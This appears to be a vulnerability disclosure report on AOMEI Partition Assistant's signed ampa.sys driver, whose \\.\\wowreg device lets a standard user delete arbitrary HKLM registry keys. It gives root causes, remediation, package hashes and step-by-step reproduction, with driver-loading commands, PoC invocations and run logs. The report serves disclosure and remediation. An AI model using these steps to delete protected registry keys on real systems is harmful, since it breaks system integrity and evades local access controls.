1. `\Device\wowreg001` is created with bare `IoCreateDevice` (no security descriptor, no `IoCreateDeviceSecure`); the default DACL grants `0x1201bf` to `Everyone`, so a standard user can open it with `GENERIC_READ|GENERIC_WRITE`.
2. IOCTL `0x222000` appends the user-supplied path to `\Registry\Machine` and passes it straight to `ZwOpenKey(KEY_ALL_ACCESS)` + `ZwEnumerateKey` + `ZwDeleteKey`, with no caller identity check and no path whitelist.
3. Concatenation only validates the user-string length (`len ≤ 512`) and does not truncate to the remaining target buffer space; `wcsncat(Dest, MasterIrp, len)` overflows `Dest[512]` and overwrites the stack cookie; `wcslen` is not bounded by `InputBufferLength` either.
4. The left-over debug branch `0x22200C` lets a standard user trigger a SYSTEM-level write to `BootExecute`.
5. `sub_123C4` calls potentially blocking `Zw*` APIs while holding a spin lock and with `__writecr8(0)` applied — an IRQL misuse.

## 9. Remediation

1. Create `\Device\wowreg001` with `IoCreateDeviceSecure` and an SDDL that allows only SYSTEM and Administrators, e.g. `D:P(A;;GA;;;SY)(A;;GA;;;BA)`; a registry-manipulation device should not be exposed to standard users.
2. Remove the `0x222000` design of "recursively delete a path supplied by the caller". If the WinPE scenario really needs registry cleanup, use a dedicated interface with a fixed path whitelist and perform `SeAccessCheck` or caller image-signature verification inside the driver.
3. Delete the `0x22200C` debug branch that writes a fixed value to `Session Manager\BootExecute`.
4. Change the string concatenation in `sub_12694` to `RtlStringCchCatNW(Dest, 512, ...)` computed from the remaining space in the target buffer, and validate the presence of a terminating NUL within `InputBufferLength` before use (checking only the user string's own length is not sufficient).
5. `sub_123C4` calling `ZwOpenKey / ZwEnumerateKey / ZwDeleteKey` (potentially blocking) with a spin lock held and CR8 cleared manually should be restructured to run at PASSIVE_LEVEL.
6. Also address the `\Device\wowrt` raw-disk passthrough surface in the same driver (`IoCreateDevice` likewise has no security descriptor, DACL is NULL) with the same approach: least-privilege SDDL + caller validation + IOCTL whitelist + remove the IRP_MJ_WRITE passthrough.


# Affected Versions and Distribution Verification

(This is a local kernel-driver vulnerability with no remote assets; this section corresponds to the "affected assets sample" of the template and provides the verification of the affected product packages, showing that the current latest release still ships the same driver.)

Tested sample:

| Item | Value |
|----|----|
| Product | AOMEI Partition Assistant |
| Tested version | 10.7.0.0 (locally installed) |
| Driver file | `C:\Windows\System32\ampa.sys` |
| File size | 38,320 bytes (x64) |
| SHA-256 | `01d51df682136cce453bb1da8964073e6bc7297ce4dae7301c753bb618a69469` |
| PE timestamp | 2015-11-10 01:34:49 UTC (never rebuilt since) |
| Digital signature | Valid, `CN="CHENGDU AOMEI Tech Co., Ltd."` |
| Installed service | `ampa`, `BINARY_PATH_NAME = \??\C:\Windows\system32\ampa.sys`, `START_TYPE = DEMAND_START` |
| Trigger condition | Once loaded with `sc start ampa` the device exists (if the product is not installed, register the same service manually with `sc create ampa type= kernel start= demand binPath= C:\Windows\System32\ampa.sys`; running Partition Assistant also loads it) |
| Analysis database | IDA opened `x64\ampa.sys` (database files in the same directory: `ampa.sys.id0/.id1/.id2/.nam/.til`; ImageBase 0x10000; `sub_xxxxx` in this report are the function names/addresses in IDA, e.g. `sub_12694` is at `0x12694`) |

The latest packages downloaded from the official website on 2026-12-18 were checked:

| Package | Size | Driver inside | SHA-256 |
|----|------|----------|---------|
| `PAInstall.zip` (contains `PAInstall.exe`, FileVersion **10.12.0**) | 43,284,452 B | packed with a proprietary wrapper, driver inside | — |
| `PAWinPEx64.7z` | 15,976,281 B | `native\wlh\amd64\fre\ampa.sys` | `01D51DF6…A69469` |
| `PAGreen.zip` (actually 7z) | 40,025,639 B | `PA_Green\native\wlh\amd64\fre\ampa.sys` | `01D51DF6…A69469` |

The four build variants extracted from `PAWinPEx64.7z`:

```
e7c36bd616a03cd9a8d9a0e6d63b84c0015391c1bd2260212ad95d45f8e8c32d  native\w2k\x86\fre\ampa.sys        (34,096 B)
d1d66a851052361324ca0316aec210db90d00b836d988742388c219e52eb78ac  native\wlh\x86\fre\ampa.sys        (35,760 B)
01d51df682136cce453bb1da8964073e6bc7297ce4dae7301c753bb618a69469  native\wlh\amd64\fre\ampa.sys      (38,320 B)  <- identical to the file in System32
fc3eb89dba30987372fc71432b069e402a5cca0747fb22562d195f873e548a05  native\wnet\amd64\fre\ampa.sys     (36,784 B)
```

Conclusion: **the current latest release (10.12.0) still ships an `ampa.sys` byte-identical to the tested sample**; this is not a legacy file affecting only old versions. This analysis/test targets the x64 version; the x86 version (34,096 bytes) was not separately reverse-engineered.

# Reproduction Steps and Evidence

Environment and prerequisites: Windows 10/11 x64; one administrator account and one standard user account.

If Partition Assistant is installed, `C:\Windows\System32\ampa.sys` exists and the `ampa` service is already registered; proceed directly to step 1. If not installed, the bundled driver can be loaded directly: copy `ampa.sys` from the installation package / WinPE package (same SHA-256 as the report sample) to `C:\Windows\System32\ampa.sys`, and register the service manually as an administrator:

```
sc create ampa type= kernel start= demand binPath= C:\Windows\System32\ampa.sys
```

(the space after `=` in `type=`, `start=` and `binPath=` is required; if error 1073 "service already exists" appears, skip this step. The service name does not affect driver behaviour; the device names `\Device\wowreg001` / `\??\wowreg` are hard-coded in the driver.)

1. Verify the driver and service

```
sc qc ampa
```

Expected: `BINARY_PATH_NAME` points to `C:\Windows\System32\ampa.sys` (the original service installed by the product uses `\??\C:\Windows\system32\ampa.sys`), `START_TYPE : 3 DEMAND_START`.

```
powershell -c "(Get-AuthenticodeSignature 'C:\Windows\System32\ampa.sys').SignerCertificate.Subject"
powershell -c "(Get-FileHash 'C:\Windows\System32\ampa.sys' -Algorithm SHA256).Hash"
```

Expected signer subject `CHENGDU AOMEI Tech Co., Ltd.` and hash `01D51DF682136CCE453BB1DA8964073E6BC7297CE4DAE7301C753BB618A69469`.

2. Load the driver

```
sc start ampa
```

Expected `STATE : 4 RUNNING`.

3. As administrator create the target key (a standard user cannot create this key, which proves the effect in the next step is outside the user's own privilege)

```
poc_ampa_wowreg.exe /setup
```

Equivalent manual step: create `HKLM\SYSTEM\CurrentControlSet\Services\ZzAomeiPocTest` with a subkey `Parameters` and any value.

4. Switch to a standard user account (not a member of Administrators, or a restricted token) and run the control first

```
poc_ampa_wowreg.exe /direct SYSTEM\CurrentControlSet\Services\ZzAomeiPocTest
```

Expected output:

```
[对照] RegDeleteKey(HKLM, "SYSTEM\CurrentControlSet\Services\ZzAomeiPocTest") = 5  (5 = ACCESS_DENIED，普通用户删不掉)
[对照] 之后 存在 = 1
```

This shows the key cannot be deleted with the user's own privileges.

Note: the `/direct` path must not start with `\`. Unlike the main path, the `/direct` branch does not strip a leading backslash; if invoked as `/direct \SYSTEM\...`, `RegDeleteKey` returns 161 (ERROR_BAD_PATHNAME) and the subsequent `key_exists` on the same invalid path also returns 0, producing a false "exists = 0" on screen. The main path (without `/direct`) strips leading `\` automatically and is unaffected.

5. Still as the standard user, go through the driver channel

```
poc_ampa_wowreg.exe \SYSTEM\CurrentControlSet\Services\ZzAomeiPocTest
```

Expected output:

```
[*] DeviceIoControl(0x222000, path="SYSTEM\CurrentControlSet\Services\ZzAomeiPocTest") ok=1 err=0
[*] 之后 SYSTEM\CurrentControlSet\Services\ZzAomeiPocTest 存在 = 0
```

Note: the expected output above is taken from `ampa_wowreg_poc.log` in the same directory (UTF-8). The PoC writes wide characters directly to stdout with `vfwprintf(stdout, ...)`; under the default CRT locale the Chinese text may be truncated at the first non-ASCII character in cmd (only ASCII fragments such as `=== AOMEI ampa.sys \\.\wowreg `, `[`, `[*] ` are shown; `ok=1 err=0` already indicates the driver call succeeded). The complete output is always in the log file; inspect it with `type ampa_wowreg_poc.log` or a UTF-8 editor.

6. Verify

```
poc_ampa_wowreg.exe /check
powershell -c "'key='+(Test-Path 'HKLM:\SYSTEM\CurrentControlSet\Services\ZzAomeiPocTest')+' sub='+(Test-Path 'HKLM:\SYSTEM\CurrentControlSet\Services\ZzAomeiPocTest\Parameters')"
```

Expected: neither the root key nor the subkey exists (`key=False sub=False`).

7. Cleanup

```
poc_ampa_wowreg.exe /clean
sc stop ampa
```

If the `ampa` service was created with `sc create` during this session, also run `sc delete ampa` to restore the environment; do not delete the `ampa` service originally installed by the product.

(Note: the compiled executable in the attachment is named `poc_ampa_wowreg.exe`; `ampa_wowreg_poc.exe` appearing in the source comments and log is the example build name — they are the same program.)

Note: all tests in this report only used the self-created `ZzAomeiPocTest` key; no real system key was deleted, and no production data was touched.

**The caller really is a standard user**: to address the objection of "results produced by running as administrator", the attack steps were executed under a restricted token: `CreateRestrictedToken(DISABLE_MAX_PRIVILEGE, SidsToDisable=[S-1-5-32-544])`, i.e. the Administrators group is marked deny-only and all privileges are removed. The process token dump:

```
user = S-1-5-21-3687282722-2617515655-1418122589-1001
groups = 15
  S-1-5-32-544  attributes=0x10  <DENY-ONLY>
privilege_count = 1
```

(`0x10` = `SE_GROUP_USE_FOR_DENY_ONLY`; only `SeChangeNotifyPrivilege` remains.)

**Full run log** (`PoC\ampa_wowreg_poc.log`, UTF-8):

```
=== AOMEI ampa.sys \\.\wowreg 任意 HKLM 注册表项删除 PoC ===
[+] 测试键已建立
    SYSTEM\CurrentControlSet\Services\ZzAomeiPocTest 存在 = 1
    SYSTEM\CurrentControlSet\Services\ZzAomeiPocTest\Parameters 存在 = 1
[i] 现在切到普通用户执行：ampa_wowreg_poc.exe \SYSTEM\CurrentControlSet\Services\ZzAomeiPocTest

=== AOMEI ampa.sys \\.\wowreg 任意 HKLM 注册表项删除 PoC ===
[对照] RegDeleteKey(HKLM, "SYSTEM\CurrentControlSet\Services\ZzAomeiPocTest") = 5  (5 = ACCESS_DENIED，普通用户删不掉)
[对照] 之后 存在 = 1

=== AOMEI ampa.sys \\.\wowreg 任意 HKLM 注册表项删除 PoC ===
[*] DeviceIoControl(0x222000, path="SYSTEM\CurrentControlSet\Services\ZzAomeiPocTest") ok=1 err=0
[*] 之后 SYSTEM\CurrentControlSet\Services\ZzAomeiPocTest 存在 = 0

=== AOMEI ampa.sys \\.\wowreg 任意 HKLM 注册表项删除 PoC ===
[i] SYSTEM\CurrentControlSet\Services\ZzAomeiPocTest 存在 = 0
[i] SYSTEM\CurrentControlSet\Services\ZzAomeiPocTest\Parameters 存在 = 0
```

**Evidence files** (all bundled in this folder):

- Driver (x64, tested sample; byte-identical to `C:\Windows\System32\ampa.sys`, SHA-256 `01d51df682136cce453bb1da8964073e6bc7297ce4dae7301c753bb618a69469`): [x64/ampa.sys](./x64/ampa.sys)
- Driver (x86 build variant, SHA-256 `e7c36bd616a03cd9a8d9a0e6d63b84c0015391c1bd2260212ad95d45f8e8c32d`): [x86/ampa.sys](./x86/ampa.sys)
- PoC source: [PoC/poc_ampa_wowreg.c](./PoC/poc_ampa_wowreg.c)
- Compiled x64 PoC: [PoC/poc_ampa_wowreg.exe](./PoC/poc_ampa_wowreg.exe)
- Full run log (control ACCESS_DENIED + deletion via the driver): [PoC/ampa_wowreg_poc.log](./PoC/ampa_wowreg_poc.log)
- Demonstration video: [傲梅分区助手ampa.mp4](./%E5%82%B2%E6%A2%85%E5%88%86%E5%8C%BA%E5%8A%A9%E6%89%8Bampa.mp4)

# Relationship to Existing CVEs (Duplicate Check)

| CVE | Product / driver | Description | Relationship to this report |
|-----|-------------|------------|--------------|
| CVE-2026-12778 (published 2026-06-21) | Partition Assistant ≤ 10.10.1 / `ampa10.sys` | `\\.\wowrt` forwards file reads/writes to the disk stack, bypassing the access check of `\\.\PhysicalDriveN`, leading to local privilege escalation | A different device (`\\.\wowrt`) in a different driver file (`ampa10.sys`, SHA-256 `4909945C…`) of the same product. This report is the `\\.\wowreg` device of `ampa.sys` with a registry recursive-deletion primitive; the code paths are different |
| CVE-2026-12779 (published 2026-06-21) | AOMEI Dynamic Disk Manager / `ddmdrv.sys` | Same class "improper device access control" | Different product, different driver |
| CVE-2026-12780 (published 2026-06-21) | AOMEI Backupper 8.3.0 / `amwrtdrv.sys` | Same class "improper device access control" | Different product, different driver |

Additional facts: the `wowreg` device does not appear at all in the public materials for CVE-2026-12778; and nearly half a year after that CVE was published, the latest 10.12.0 package fetched for this report is still distributing the same `ampa.sys` (identical hash), showing that the vendor has not modified this driver.

# References

1. Vendor website: https://www.disktool.cn
2. Product download page (source of the packages fetched for this report): https://www.disktool.cn/download.html
3. Packages containing the affected driver: https://www.disktool.cn/go/download/PAWinPEx64.7z, https://www.disktool.cn/go/download/PAGreen.zip
4. CVE-2026-12778: https://nvd.nist.gov/vuln/detail/CVE-2026-12778
5. CVE-2026-12779: https://nvd.nist.gov/vuln/detail/CVE-2026-12779
6. CVE-2026-12780: https://nvd.nist.gov/vuln/detail/CVE-2026-12780
